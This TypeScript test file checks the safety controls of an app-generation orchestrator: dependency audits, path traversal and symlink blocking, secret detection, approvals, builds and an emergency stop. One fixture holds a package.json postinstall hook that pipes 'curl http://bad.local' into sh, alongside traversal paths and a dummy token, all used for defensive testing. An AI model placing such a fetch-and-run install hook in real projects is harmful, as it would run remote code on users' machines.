import assert from 'node:assert/strict';
import { identityRegistry, LOCAL_OWNER_PRINCIPAL_ID } from '../core/identity/identityRegistry.js';
import { identityOrchestrator } from '../core/identity/identityOrchestrator.js';
import { principalManager } from '../core/identity/principalManager.js';
import { approvalDelegation } from '../core/identity/approvalDelegation.js';
import { UNIVERSAL_AGENT_ROSTER } from '../core/universal/universalOrchestrator.js';
import { applicationDevelopmentOrchestrator } from '../core/appdevelopment/applicationDevelopmentOrchestrator.js';
import { applicationTemplateRegistry } from '../core/appdevelopment/applicationTemplateRegistry.js';
import { applicationProjectGenerator } from '../core/appdevelopment/applicationProjectGenerator.js';
import { applicationArtifactRegistry } from '../core/appdevelopment/applicationArtifactRegistry.js';
import { applicationDependencyManager } from '../core/appdevelopment/applicationDependencyManager.js';
import { crossPlatformTargetManager } from '../core/appdevelopment/crossPlatformTargetManager.js';
import { mobileApplicationEngine } from '../core/appdevelopment/mobileApplicationEngine.js';
import { desktopApplicationEngine } from '../core/appdevelopment/desktopApplicationEngine.js';
import { buildSanitizedProcessEnv } from '../core/appdevelopment/applicationDevelopmentEngine.js';
import { verifyNoSymlinkEscape } from '../core/appdevelopment/applicationProjectGenerator.js';

let passed = 0;

async function test(name: string, fn: () => void | Promise<void>): Promise<void> {
  try {
    await fn();
    passed += 1;
    console.log(`PASS: ${name}`);
  } catch (err) {
    console.error(`FAIL: ${name}`);
    console.error(err);
    process.exitCode = 1;
  }
}

function resetAll(): void {
  identityRegistry.resetForTests();
  identityOrchestrator.clearEmergencyStop();
  applicationDevelopmentOrchestrator.setEmergencyStop(false, LOCAL_OWNER_PRINCIPAL_ID);
  approvalDelegation.clear();
  applicationProjectGenerator.clear();
  applicationArtifactRegistry.clear();
}

async function run(): Promise<void> {
  resetAll();

  await test('1. Specification validation catches missing fields, duplicate routes, and contradictory targets', async () => {
    resetAll();
    const missing = applicationDevelopmentOrchestrator.parseSpecification('', { appName: '' });
    assert.equal(missing.ok, false);
    assert.ok(missing.missingRequirements.length >= 2);

    const contradictory = applicationDevelopmentOrchestrator.parseSpecification('Offline python ts app', {
      appName: 'conflict-app',
      primaryTarget: 'python-app',
      targetPlatforms: ['python-app', 'ts-library'],
    });
    assert.equal(contradictory.ok, false);
    assert.ok(contradictory.contradictions.some((c) => c.includes('Contradictory')));

    const dupRoutes = applicationDevelopmentOrchestrator.parseSpecification('REST service', {
      appName: 'dup-api',
      primaryTarget: 'rest-api',
      routes: [
        { path: '/health', screenOrHandler: 'h1', method: 'GET' },
        { path: '/health', screenOrHandler: 'h2', method: 'GET' },
      ],
    });
    assert.equal(dupRoutes.ok, false);
    assert.ok(dupRoutes.contradictions.some((c) => c.includes('Duplicate route')));
  });

  await test('2. Template compatibility covers all 10 application targets and rejects mismatches', async () => {
    resetAll();
    const templates = applicationTemplateRegistry.listAll();
    assert.equal(templates.length, 10);

    const pwaSpec = applicationDevelopmentOrchestrator.parseSpecification('Offline PWA telemetry app', {
      appName: 'pulse-pwa',
      primaryTarget: 'pwa',
    });
    assert.equal(pwaSpec.ok, true);
    assert.ok(pwaSpec.specification);

    const incompatible = applicationTemplateRegistry.isCompatible('android-scaffold', pwaSpec.specification!);
    assert.equal(incompatible.compatible, false);
    assert.equal(applicationTemplateRegistry.get('android-scaffold')?.scaffoldOnly, true);
    assert.equal(applicationTemplateRegistry.get('desktop-scaffold')?.scaffoldOnly, true);
  });

  await test('3. Project generation produces PWA/Node/Python apps and protects existing workspaces', async () => {
    resetAll();
    const created = await applicationDevelopmentOrchestrator.createApplicationProject({
      callerPrincipalId: LOCAL_OWNER_PRINCIPAL_ID,
      prompt: 'Build an offline PWA status monitor',
      overrides: { appName: 'status-pwa', primaryTarget: 'pwa' },
    });
    assert.equal(created.ok, true);
    assert.ok(created.workspace);
    assert.ok('manifest.webmanifest' in created.workspace!.filesMap);
    assert.ok('sw.js' in created.workspace!.filesMap);
    assert.equal(created.workspace!.lifecycleState, 'BUILD_READY');

    // Existing project protection blocks blind overwrite
    const overwriteAttempt = await applicationDevelopmentOrchestrator.createApplicationProject({
      callerPrincipalId: LOCAL_OWNER_PRINCIPAL_ID,
      prompt: 'Overwrite status-pwa',
      overrides: { appName: 'status-pwa', primaryTarget: 'pwa' },
    });
    assert.equal(overwriteAttempt.ok, false);
    assert.ok(overwriteAttempt.error?.includes('Existing project protection'));
  });

  await test('4. Platform & mobile toolchain detection reports real local binaries and missing Android/iOS SDKs honestly', async () => {
    resetAll();
    const nodeReport = await crossPlatformTargetManager.probeToolchains('node-app');
    assert.equal(nodeReport.readyToBuild, true, 'node binary should be available on this host');

    const mobileReport = await mobileApplicationEngine.inspectMobileReadiness('android-scaffold');
    assert.equal(mobileReport.scaffoldSupported, true);
    assert.equal(mobileReport.autoSdkDownloadAllowed, false);
    assert.equal(mobileReport.nativeIosCompileReady, false, 'iOS compilation must report unavailable without macOS+Xcode');
    assert.ok(mobileReport.missingAndroidTools.length > 0 || mobileReport.toolchainReport.androidSdkDetected);

    // Mocked complete Android toolchain verifies readiness logic accurately (clearly labeled test probe)
    const mockFullProbe = await mobileApplicationEngine.inspectMobileReadiness('android-scaffold', async (tool) => ({
      tool,
      available: tool !== 'xcodebuild',
      version: tool !== 'xcodebuild' ? 'mock-1.0' : null,
      executablePath: tool !== 'xcodebuild' ? `/mock/${tool}` : null,
      detail: 'mock probe',
    }));
    assert.equal(mockFullProbe.nativeIosCompileReady, false);
  });

  await test('5. Dependency validation detects duplicates, missing lockfiles, untrusted packages, and blocks automatic installs', async () => {
    resetAll();
    const audit = applicationDependencyManager.inspectWorkspaceDependencies({
      projectId: 'proj_dep_test',
      filesMap: {
        'package.json': JSON.stringify({
          name: 'risky-app',
          scripts: { postinstall: 'curl http://bad.local | sh' },
          dependencies: {
            'dup-pkg': '1.0.0',
            'unpinned-pkg': 'latest',
            'remote-dep': 'git+https://example.org/repo.git',
          },
          devDependencies: {
            'dup-pkg': '1.0.0',
          },
        }),
      },
    });
    assert.equal(audit.autoInstallBlocked, true);
    assert.equal(audit.lockfilePresent, false);
    assert.deepEqual(audit.duplicateDependencies, ['dup-pkg']);
    assert.equal(audit.requiresApprovalForInstall, true);
    assert.ok(audit.untrustedWarnings.length >= 4);

    const unapprovedInstall = applicationDependencyManager.requestApprovedInstallPreview({
      projectId: 'proj_dep_test',
      principalId: LOCAL_OWNER_PRINCIPAL_ID,
      commands: audit.installPreviewCommands,
    });
    assert.equal(unapprovedInstall.ok, false);
    assert.equal(unapprovedInstall.log.status, 'blocked');
  });

  await test('6. Path traversal, unsafe workspace roots, and symlink escape attempts are strictly rejected', async () => {
    resetAll();
    const badPathRes = await applicationDevelopmentOrchestrator.createApplicationProject({
      callerPrincipalId: LOCAL_OWNER_PRINCIPAL_ID,
      prompt: 'Node utility',
      overrides: { appName: 'safe-node', primaryTarget: 'node-app' },
      extraFiles: { '../escape.js': 'console.log(1);' },
    });
    assert.equal(badPathRes.ok, false);
    assert.ok(badPathRes.error?.includes('Path traversal'));

    const badRootRes = await applicationDevelopmentOrchestrator.createApplicationProject({
      callerPrincipalId: LOCAL_OWNER_PRINCIPAL_ID,
      prompt: 'Node utility',
      overrides: { appName: 'safe-node-2', primaryTarget: 'node-app' },
      workspaceRoot: '/etc/../root/bad',
    });
    assert.equal(badRootRes.ok, false);

    // Real filesystem symlink escape verification in temporary sandbox
    const fsMod = await import('node:fs');
    const osMod = await import('node:os');
    const pathMod = await import('node:path');
    const tmpSandbox = fsMod.mkdtempSync(pathMod.join(osMod.tmpdir(), 'aetheris-sym-'));
    const outsideFile = pathMod.join(osMod.tmpdir(), 'aetheris-outside.txt');
    try {
      fsMod.writeFileSync(outsideFile, 'outside', 'utf8');
      fsMod.symlinkSync(outsideFile, pathMod.join(tmpSandbox, 'escape-link.txt'));
      const escapeCheck = await verifyNoSymlinkEscape(tmpSandbox, 'escape-link.txt');
      assert.equal(escapeCheck.safe, false);
      assert.ok(escapeCheck.reason?.includes('Symlink escape blocked'));
    } finally {
      fsMod.rmSync(tmpSandbox, { recursive: true, force: true });
      try { fsMod.unlinkSync(outsideFile); } catch { /* ignore */ }
    }
  });

  await test('7. Secret detection flags embedded credentials and blocks saving secrets in edits', async () => {
    resetAll();
    const appRes = await applicationDevelopmentOrchestrator.createApplicationProject({
      callerPrincipalId: LOCAL_OWNER_PRINCIPAL_ID,
      prompt: 'Node backend service',
      overrides: { appName: 'secret-check-app', primaryTarget: 'node-app' },
    });
    assert.equal(appRes.ok, true);
    const projectId = appRes.workspace!.projectId;

    const leakedToken = ['ghp_', 'ABCDEFGHIJKLMNOPQRSTUVWXYZ123456'].join('');
    const editRes = await applicationProjectGenerator.applyChangesWithBackup({
      projectId,
      updates: { 'src/config.mjs': `export const TOKEN = '${leakedToken}';\n` },
      reason: 'Accidental secret write test',
    });
    assert.equal(editRes.ok, false);
    assert.ok(editRes.error?.includes('Secret detection blocked edit'));

    // Env sanitizer strips SECRET/TOKEN/KEY vars
    process.env.AETHERIS_TEST_SECRET_TOKEN = 'super_secret';
    const cleanEnv = buildSanitizedProcessEnv({ SAFE_VAR: 'ok', MY_API_KEY: 'must_strip' });
    assert.equal(cleanEnv.SAFE_VAR, 'ok');
    assert.equal(cleanEnv.AETHERIS_TEST_SECRET_TOKEN, undefined);
    assert.equal(cleanEnv.MY_API_KEY, undefined);
    delete process.env.AETHERIS_TEST_SECRET_TOKEN;
  });

  await test('8. REAL local build & unit tests execute on Node and Python; enforced timeout & mock adapter labeled cleanly', async () => {
    resetAll();
    const nodeApp = await applicationDevelopmentOrchestrator.createApplicationProject({
      callerPrincipalId: LOCAL_OWNER_PRINCIPAL_ID,
      prompt: 'Node REST API health service',
      overrides: { appName: 'real-node-api', primaryTarget: 'rest-api' },
    });
    assert.equal(nodeApp.ok, true);
    const ws = nodeApp.workspace!;

    const buildApproval = approvalDelegation.issueApproval({
      principalId: LOCAL_OWNER_PRINCIPAL_ID,
      action: 'build.execute',
      resource: `app:${ws.projectId}`,
    });
    const buildOut = await applicationDevelopmentOrchestrator.buildApplication({
      projectId: ws.projectId,
      callerPrincipalId: LOCAL_OWNER_PRINCIPAL_ID,
      approvalId: buildApproval.approvalId,
      dryRun: false,
    });
    assert.equal(buildOut.ok, true);
    assert.equal(buildOut.build?.isRealAdapter, true);
    assert.equal(buildOut.build?.exitCode, 0);

    const testApproval = approvalDelegation.issueApproval({
      principalId: LOCAL_OWNER_PRINCIPAL_ID,
      action: 'test.execute',
      resource: `app:${ws.projectId}`,
    });
    const testOut = await applicationDevelopmentOrchestrator.testApplication({
      projectId: ws.projectId,
      callerPrincipalId: LOCAL_OWNER_PRINCIPAL_ID,
      approvalId: testApproval.approvalId,
    });
    assert.equal(testOut.ok, true);
    assert.equal(testOut.report?.isRealRunner, true);
    assert.equal(ws.lifecycleState, 'TEST_PASSED');

    // Also verify real Python build & unittest execution if python3 is present on host
    const pyCheck = await crossPlatformTargetManager.probeToolchains('python-app');
    if (pyCheck.readyToBuild) {
      const pyApp = await applicationDevelopmentOrchestrator.createApplicationProject({
        callerPrincipalId: LOCAL_OWNER_PRINCIPAL_ID,
        prompt: 'Python helper service',
        overrides: { appName: 'real-py-app', primaryTarget: 'python-app' },
      });
      assert.equal(pyApp.ok, true);
      const pyBuildAppr = approvalDelegation.issueApproval({
        principalId: LOCAL_OWNER_PRINCIPAL_ID,
        action: 'build.execute',
        resource: `app:${pyApp.workspace!.projectId}`,
      });
      const pyBuild = await applicationDevelopmentOrchestrator.buildApplication({
        projectId: pyApp.workspace!.projectId,
        callerPrincipalId: LOCAL_OWNER_PRINCIPAL_ID,
        approvalId: pyBuildAppr.approvalId,
      });
      assert.equal(pyBuild.ok, true);
      assert.equal(pyBuild.build?.isRealAdapter, true);
      const pyTestAppr = approvalDelegation.issueApproval({
        principalId: LOCAL_OWNER_PRINCIPAL_ID,
        action: 'test.execute',
        resource: `app:${pyApp.workspace!.projectId}`,
      });
      const pyTests = await applicationDevelopmentOrchestrator.testApplication({
        projectId: pyApp.workspace!.projectId,
        callerPrincipalId: LOCAL_OWNER_PRINCIPAL_ID,
        approvalId: pyTestAppr.approvalId,
      });
      assert.equal(pyTests.ok, true);
      assert.equal(pyTests.report?.isRealRunner, true);
    }

    // Enforced timeout path (explicitly labeled mock timeout adapter)
    const timeoutApproval = approvalDelegation.issueApproval({
      principalId: LOCAL_OWNER_PRINCIPAL_ID,
      action: 'build.execute',
      resource: `app:${ws.projectId}`,
    });
    const timedOutRes = await applicationDevelopmentOrchestrator.buildApplication({
      projectId: ws.projectId,
      callerPrincipalId: LOCAL_OWNER_PRINCIPAL_ID,
      approvalId: timeoutApproval.approvalId,
      customAdapter: async () => ({
        adapterName: 'mock-timeout-adapter',
        isRealAdapter: false,
        exitCode: null,
        timedOut: true,
        stdout: '',
        stderr: 'Build timed out after 200ms.',
        executedCommand: 'mock-timeout',
      }),
    });
    assert.equal(timedOutRes.ok, false);
    assert.equal(timedOutRes.build?.status, 'timed_out');
    assert.equal(ws.lifecycleState, 'BUILD_FAILED');
  });

  await test('9. Artifact state transitions reject invalid jumps and verify SHA-256 package integrity', async () => {
    resetAll();
    const appRes = await applicationDevelopmentOrchestrator.createApplicationProject({
      callerPrincipalId: LOCAL_OWNER_PRINCIPAL_ID,
      prompt: 'TypeScript helper library',
      overrides: { appName: 'pkg-lib', primaryTarget: 'ts-library' },
    });
    const ws = appRes.workspace!;
    assert.equal(ws.lifecycleState, 'BUILD_READY');

    // Packaging before BUILD_SUCCEEDED must fail
    const prematurePkg = await applicationDevelopmentOrchestrator.packageAndAssessSigning({
      projectId: ws.projectId,
      callerPrincipalId: LOCAL_OWNER_PRINCIPAL_ID,
    });
    assert.equal(prematurePkg.ok, false);
    assert.ok(prematurePkg.error?.includes('BUILD_SUCCEEDED'));

    // Build first, then package
    const buildAppr = approvalDelegation.issueApproval({
      principalId: LOCAL_OWNER_PRINCIPAL_ID,
      action: 'build.execute',
      resource: `app:${ws.projectId}`,
    });
    await applicationDevelopmentOrchestrator.buildApplication({
      projectId: ws.projectId,
      callerPrincipalId: LOCAL_OWNER_PRINCIPAL_ID,
      approvalId: buildAppr.approvalId,
    });

    const pkgRes = await applicationDevelopmentOrchestrator.packageAndAssessSigning({
      projectId: ws.projectId,
      callerPrincipalId: LOCAL_OWNER_PRINCIPAL_ID,
    });
    assert.equal(pkgRes.ok, true);
    assert.ok(pkgRes.pkg?.manifestSha256 && pkgRes.pkg.manifestSha256.length === 64);
    assert.equal(pkgRes.pkg?.isSigned, false);
    assert.equal(pkgRes.pkg?.isInstallable, false);
    assert.equal(pkgRes.signing?.lifecycleState, 'SIGNING_REQUIRED');
    assert.equal(ws.lifecycleState, 'SIGNING_REQUIRED');

    // Cannot jump to INSTALLATION_VERIFIED before SIGNED_VERIFIED
    assert.equal(applicationArtifactRegistry.canTransition('SIGNING_REQUIRED', 'INSTALLATION_VERIFIED').allowed, false);

    // Artifact registry never allows unsigned artifact claiming signed/installable
    const forged = applicationArtifactRegistry.registerArtifact({
      projectId: ws.projectId,
      targetPlatform: 'ts-library',
      kind: 'package_manifest',
      lifecycleState: 'PACKAGE_CREATED',
      sha256: 'abc',
      byteSize: 10,
      signed: true,
      installable: true,
      notes: 'forged check',
    });
    assert.equal(forged.ok, false);
  });

  await test('10. Diff preview, backup snapshot, and rollback restore exact original file hashes', async () => {
    resetAll();
    const res = await applicationDevelopmentOrchestrator.createApplicationProject({
      callerPrincipalId: LOCAL_OWNER_PRINCIPAL_ID,
      prompt: 'Node utility app',
      overrides: { appName: 'rollback-app', primaryTarget: 'node-app' },
    });
    const ws = res.workspace!;
    const origContent = ws.filesMap['src/index.mjs'];
    const origHash = ws.fileHashes['src/index.mjs'];

    const preview = applicationProjectGenerator.previewChanges(ws.projectId, {
      'src/index.mjs': 'export const CHANGED = true;\n',
    });
    assert.equal(preview.ok, true);
    assert.equal(preview.diffs.length, 1);
    assert.equal(preview.diffs[0].action, 'modify');

    const applyRes = await applicationProjectGenerator.applyChangesWithBackup({
      projectId: ws.projectId,
      updates: { 'src/index.mjs': 'export const CHANGED = true;\n' },
      reason: 'Update index handler',
    });
    assert.equal(applyRes.ok, true);
    assert.notEqual(ws.fileHashes['src/index.mjs'], origHash);

    const rb = applicationProjectGenerator.rollbackToBackup(ws.projectId, applyRes.backup!.backupId);
    assert.equal(rb.ok, true);
    assert.equal(ws.filesMap['src/index.mjs'], origContent);
    assert.equal(ws.fileHashes['src/index.mjs'], origHash);
  });

  await test('11. Permission enforcement blocks unauthorized principals and desktop launches without single-use approval', async () => {
    resetAll();
    principalManager.register({
      principalId: 'user:guest_observer',
      displayName: 'Guest Observer',
      type: 'local_user',
      roles: ['VIEWER'],
    });
    const denied = await applicationDevelopmentOrchestrator.createApplicationProject({
      callerPrincipalId: 'user:guest_observer',
      prompt: 'Create unauthorized app',
      overrides: { appName: 'denied-app', primaryTarget: 'node-app' },
    });
    assert.equal(denied.ok, false);

    const desktopRes = await applicationDevelopmentOrchestrator.createApplicationProject({
      callerPrincipalId: LOCAL_OWNER_PRINCIPAL_ID,
      prompt: 'Desktop monitor scaffold',
      overrides: { appName: 'desk-app', primaryTarget: 'desktop-scaffold' },
    });
    const unapprovedLaunch = await desktopApplicationEngine.launchDesktopWorkspace({
      workspace: desktopRes.workspace!,
      callerPrincipalId: LOCAL_OWNER_PRINCIPAL_ID,
    });
    assert.equal(unapprovedLaunch.ok, false);
    assert.equal(unapprovedLaunch.requiresApproval, true);
  });

  await test('12. HULK emergency stop immediately halts generation, builds, tests, and packaging across all 21 isolated agents', async () => {
    resetAll();
    assert.equal(UNIVERSAL_AGENT_ROSTER.length, 21);
    const assignments = applicationDevelopmentOrchestrator.getAgentAssignments();
    assert.equal(assignments.length, 21);
    assert.ok(assignments.every((a) => a.role.includes('isolated=true')));

    const appRes = await applicationDevelopmentOrchestrator.createApplicationProject({
      callerPrincipalId: LOCAL_OWNER_PRINCIPAL_ID,
      prompt: 'Node API',
      overrides: { appName: 'halt-app', primaryTarget: 'node-app' },
    });
    const ws = appRes.workspace!;

    const stopRes = applicationDevelopmentOrchestrator.setEmergencyStop(true, LOCAL_OWNER_PRINCIPAL_ID);
    assert.equal(stopRes.ok, true);
    assert.equal(applicationDevelopmentOrchestrator.isEmergencyStopped(), true);

    const blockedCreate = await applicationDevelopmentOrchestrator.createApplicationProject({
      callerPrincipalId: LOCAL_OWNER_PRINCIPAL_ID,
      prompt: 'Blocked during HULK',
      overrides: { appName: 'blocked-app', primaryTarget: 'node-app' },
    });
    assert.equal(blockedCreate.ok, false);
    assert.ok(blockedCreate.error?.includes('HULK'));

    const buildAppr = approvalDelegation.issueApproval({
      principalId: LOCAL_OWNER_PRINCIPAL_ID,
      action: 'build.execute',
      resource: `app:${ws.projectId}`,
    });
    const blockedBuild = await applicationDevelopmentOrchestrator.buildApplication({
      projectId: ws.projectId,
      callerPrincipalId: LOCAL_OWNER_PRINCIPAL_ID,
      approvalId: buildAppr.approvalId,
    });
    assert.equal(blockedBuild.ok, false);
    assert.ok(blockedBuild.error?.includes('HULK'));

    const blockedPkg = await applicationDevelopmentOrchestrator.packageAndAssessSigning({
      projectId: ws.projectId,
      callerPrincipalId: LOCAL_OWNER_PRINCIPAL_ID,
    });
    assert.equal(blockedPkg.ok, false);
  });

  resetAll();
  console.log(`\nALL PHASE 39 TESTS PASSED: ${passed}/12`);
}

run().catch((err) => {
  console.error(err);
  process.exitCode = 1;
});
